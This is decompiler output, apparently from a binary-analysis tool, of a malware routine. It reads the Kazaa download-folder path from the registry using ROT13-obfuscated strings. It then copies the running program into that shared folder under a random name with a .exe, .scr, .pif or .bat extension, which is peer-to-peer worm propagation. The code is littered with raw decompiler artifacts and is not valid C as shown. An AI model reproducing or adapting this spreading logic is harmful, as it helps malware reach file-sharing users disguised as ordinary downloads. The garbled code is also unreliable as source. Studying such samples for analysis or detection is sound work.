extern char g_4f32a0;  // "e"
extern char g_4f32a8;  // "r"
extern char g_4f32b0;  // "f"
extern char g_4f32b8;  // "t"
extern char g_4f392c;

void VM_1()
{
    int <0x4e6f6e653531383136323130[is_2]|Stack bp0, 1 B>;  // [bp+0x0]
    int tmp_29;  // tmp #29
    int tmp_14;  // tmp #14
    int tmp_1087;  // tmp #1087
    int tmp_111;  // tmp #111
    unsigned int v0;  // [bp-0x1a8]
    int tmp_830;  // tmp #830
    int tmp_897;  // tmp #897
    unsigned int v1;  // [bp-0x1a4]
    unsigned int v2;  // [bp-0x1a0]
    char *v3;  // [bp-0x198], Other Possible Types: unsigned int
    unsigned int v4;  // [bp-0x190]
    unsigned int v5;  // [bp-0x18c], Other Possible Types: char *
    unsigned int v6;  // [bp-0x188]
    unsigned int v7;  // [bp-0x186]
    unsigned int v8;  // [bp-0x184], Other Possible Types: char *, unsigned short
    unsigned short v9;  // [bp-0x182]
    unsigned short v10;  // [bp-0x180]
    char *v12;  // [bp-0x174]
    char v13;  // [bp-0x170]
    unsigned int v14;  // [bp-0x16c]
    char v15;  // [bp-0x168]
    char v16;  // [bp-0x129]
    char v17;  // [bp-0x128]
    char v18;  // [bp-0x28]
    unsigned int v19;  // [bp-0x8]
    unsigned int v20;  // [bp-0x4]
    unsigned int v21;  // [bp+0x0]
    unsigned int v22;  // [bp+0x4]
    unsigned int v23;  // [bp+0xc]
    unsigned int v24;  // [bp+0x10]
    unsigned int v25;  // [bp+0x14]
    unsigned int v26;  // [bp+0x1c]
    unsigned int v27;  // [bp+0x20]
    unsigned int v28;  // [bp+0x24]
    unsigned int v29;  // [bp+0x28]
    unsigned int v30;  // [bp+0x2c]
    unsigned int v31;  // [bp+0x30]
    unsigned int v32;  // [bp+0x34]
    char *v33;  // [bp+0x38]
    unsigned int v34;  // [bp+0x3c]
    char *v35;  // ecx
    char *v36;  // eax
    unsigned int v37;  // eax
    unsigned int v38;  // eax
    char *v39;  // eax
    unsigned short v40;  // dx
    char *v41;  // eax
    unsigned int v42;  // ac
    char *v43;  // eax
    unsigned int v44;  // d
    unsigned int v45;  // id
    char *v46;  // eax
    unsigned int v47;  // eax
    unsigned int v48;  // eax
    unsigned int v49;  // eax

    v20 = &<0x4e6f6e653531383136323130[is_2]|Stack bp0, 1 B>;
    v19 = 3141592654 ^ &v20;
    v12 = v35;
    v14 = 0x100;
    v36 = GetTickCount();
    srand(v36);
    memset(&v15, NULL, 0x40);
    memset(&v18, NULL, 0x20);
    CiphStr(&v15, "Fbsgjner\\Xnmnn\\Genafsre");
    CiphStr(&v18, "QyQve0");
    memset(&v17, NULL, 0x100);
    v37 = RegOpenKeyExA(0x80000001, &v15, 0, 1, &v13);
    if (!v37)
    {
        v38 = RegQueryValueExA(*((int *)&v13), &v18, NULL, NULL, &v17, &v14);
        if (!v38)
        {
            RegCloseKey(*((int *)&v13));
            if (v17)
            {
                v39 = strlen(&v17);
                v10 = *((char *)(&v16 + v39));
                v9 = (char)v10;
                v40 = ~((char)v9 & (char)v10);
                tmp_29 = (char)v40;
                *((char *)&v40) = (char)v40 + 47;
                v4 = -2070 & ([D] x86g_calculate_eflags_all(0xd<32>, Conv(8->32, (BitwiseNeg Conv(16->8, dx<2>))), 0x0<32>, 0x0<32>) | 514 | 0x200000) | 2069 & ([D] x86g_calculate_eflags_all(0x1<32>, t29, 0x2f<32>, 0x0<32>) | 514 | 0x200000);
                if (*((char *)(&v16 + v39)) == 47)
                {
                    v41 = strlen(&v17);
                    *((char *)(&v16 + v41)) = 92;
                    v4 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | 0x200000;
                }
                v3 = v4;
                v44 = (v3 >> 10 == 1 ? -1 : 1);
                v45 = v3 >> 21 & 1;
                v42 = v3 >> 18 & 1;
                v43 = strlen(&v17);
                tmp_14 = v43;
                tmp_1087 = *((char *)(&v16 + v43));
                *((unsigned short *)&v43) = ~(*((char *)(&v16 + v43)));
                tmp_111 = (char)v43;
                *((char *)&v43) = (char)v43 + 92;
                v9 = (unsigned short)v43;
                v8 = (char)v9;
                v4 = -2070 & ([D] x86g_calculate_eflags_all(0xd<32>, Conv(8->32, (BitwiseNeg (Load(addr=stack_base-388, size=1, endness=Iend_LE) | Load(addr=stack_base-386, size=1, endness=Iend_LE)))), 0x0<32>, 0x0<32>) | 514 | v44 & 0x400 | v45 * 0x200000 & 0x200000 | v42 * 0x40000 & 0x40000) | 2069 & ([D] x86g_calculate_eflags_all(0x1<32>, t111, 0x5c<32>, 0x0<32>) | 514 | v44 & 0x400 | v45 * 0x200000 & 0x200000 | v42 * 0x40000 & 0x40000);
                v3 = tmp_14;
                if (tmp_1087 != 92)
                {
                    v2 = v4;
                    v44 = (v2 >> 10 == 1 ? -1 : 1);
                    v45 = v2 >> 21 & 1;
                    v42 = v2 >> 18 & 1;
                    v46 = strcat(&v17, "\\");
                    v4 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v44 & 0x400 | (v2 >> 21 & 1) * 0x200000 & 0x200000 | (v2 >> 18 & 1) * 0x40000 & 0x40000;
                    v3 = v46;
                }
                v25 = 0xf0000;
                v28 = &v20;
                v21 = "QyQve0";
                v31 = &v17;
                v30 = &g_4f3294;
                v33 = v3;
                v23 = strlen;
                v24 = v4;
                v34 = strcat;
                v27 = "QyQve0";
                v26 = 138783;
                v20 = 514 | v44 & 0x400 | v45 * 0x200000 & 0x200000 | v42 * 0x40000 & 0x40000;
                v22 = 514 | v44 & 0x400 | v45 * 0x200000 & 0x200000 | v42 * 0x40000 & 0x40000;
                v29 = rand;
                v20 = 514 | v44 & 0x400 | v45 * 0x200000 & 0x200000 | v42 * 0x40000 & 0x40000;
                v32 = 514 | v44 & 0x400 | v45 * 0x200000 & 0x200000 | v42 * 0x40000 & 0x40000;
                v47 = rand();
                v5 = v47 & 2147483655;
                if ((v47 & 2147483655) < 0)
                {
                    v8 = (v5 - 1 | ~(7)) + 1;
                    v5 = v8;
                }
                v7 = v5;
                v8 = (&g_4f392c)[v7];
                v48 = strlen(&v17);
                strcpy(&(&v17)[v48], v8);
                strcat(&v17, ".");
                v49 = rand();
                v0 = (~(v49 >> 31) + 1 CONCAT v49) /m 6 >> 32;
                if (!(int)((~(v49 >> 31) + 1 CONCAT v49) /m 6 >> 32))
                {
LABEL_353235303537353534373839303630:
                    strcat(&v17, "ex");
                    v5 = &g_4f32a0;
                }
                else
                {
                    v8 = ~(v0) + 1;
                    v6 = v8;
                    tmp_830 = v8;
                    v8 = ~(v6 & v8);
                    v0 = v8;
                    if (!~(v6 & tmp_830))
                        goto LABEL_353235303537353534373839303630;
                    v8 = ~(~(v0) + 1);
                    v1 = v8;
                    if (v0 != 1)
                    {
                        v8 = ~(v1) + 1;
                        v6 = v8;
                        tmp_897 = v8;
                        v8 = ~(v6 & v8);
                        v1 = v8;
                        if (~(v6 & tmp_897))
                        {
                            if (v1 != 1)
                            {
                                strcat(&v17, "ba");
                                v5 = &g_4f32b8;
                                goto LABEL_353337303939323534313532363130;
                            }
                            else
                            {
                                strcat(&v17, "pi");
                                v5 = &g_4f32b0;
                                goto LABEL_353337303939323534313532363130;
                            }
                        }
                    }
                    strcat(&v17, "sc");
                    v5 = &g_4f32a8;
LABEL_353337303939323534313532363130:
                }
                strcat(&v17, v5);
                CopyFileA(v12, &v17, 1);
            }
        }
    }
    return;
}
